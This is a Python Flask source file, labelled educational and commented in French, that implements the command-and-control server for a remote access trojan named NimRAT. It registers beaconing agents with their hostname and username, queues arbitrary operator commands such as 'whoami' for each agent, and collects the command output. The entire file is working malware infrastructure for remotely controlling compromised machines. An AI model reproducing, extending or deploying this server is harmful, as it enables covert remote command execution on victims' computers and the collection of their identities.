#!/usr/bin/env python3
"""
Simple C2 Server for NimRAT
Educational purposes only
"""

from flask import Flask, request, jsonify
from datetime import datetime
import json

app = Flask(__name__)

# Stocker les agents connectés
agents = {}
commands_queue = {}

@app.route('/beacon', methods=['POST'])
def beacon():
    """Endpoint pour les beacons des agents"""
    try:
        data = request.get_json()
        agent_id = data.get('agent_id', 'unknown')
        
        # Mettre à jour les infos de l'agent
        agents[agent_id] = {
            'last_seen': datetime.now(),
            'data': data
        }
        
        print(f"[{datetime.now()}] Beacon from {agent_id}")
        print(f"  Hostname: {data.get('hostname')}")
        print(f"  User: {data.get('username')}")
        print("-" * 60)
        
        # Vérifier s'il y a des commandes en attente
        if agent_id in commands_queue:
            cmd = commands_queue.pop(agent_id)
            print(f"[*] Sending command to {agent_id}: {cmd}")
            return cmd
        
        return "sleep"
        
    except Exception as e:
        print(f"[-] Error: {e}")
        return "sleep"

@app.route('/result', methods=['POST'])
def result():
    """Endpoint pour les résultats de commandes"""
    try:
        data = request.get_json()
        agent_id = data.get('agent_id', 'unknown')
        output = data.get('output', '')
        
        print(f"\n[{datetime.now()}] Result from {agent_id}:")
        print("=" * 60)
        print(output)
        print("=" * 60)
        print()
        
        return "OK"
        
    except Exception as e:
        print(f"[-] Error: {e}")
        return "ERROR"

@app.route('/agents', methods=['GET'])
def list_agents():
    """Liste les agents connectés"""
    active_agents = []
    
    for agent_id, info in agents.items():
        active_agents.append({
            'agent_id': agent_id,
            'last_seen': info['last_seen'].isoformat(),
            'hostname': info['data'].get('hostname'),
            'username': info['data'].get('username')
        })
    
    return jsonify(active_agents)

@app.route('/command/<agent_id>', methods=['POST'])
def send_command(agent_id):
    """Envoie une commande à un agent spécifique"""
    cmd = request.get_data(as_text=True)
    commands_queue[agent_id] = cmd
    print(f"[*] Queued command for {agent_id}: {cmd}")
    return "Command queued"

if __name__ == '__main__':
    print("""
╔═══════════════════════════════════════════════════════════╗
║            NimRAT C2 Server - Educational                 ║
║                                                           ║
║  Server running on http://0.0.0.0:8080                   ║
║                                                           ║
║  Endpoints:                                              ║
║    POST /beacon     - Receive agent beacons             ║
║    POST /result     - Receive command results           ║
║    GET  /agents     - List active agents                ║
║    POST /command/<id> - Send command to agent           ║
║                                                           ║
║  Usage:                                                  ║
║    curl http://localhost:8080/agents                    ║
║    curl -X POST http://localhost:8080/command/AGENT-ID \\ ║
║         -d "whoami"                                      ║
╚═══════════════════════════════════════════════════════════╝
""")
    
    app.run(host='0.0.0.0', port=8080, debug=True)
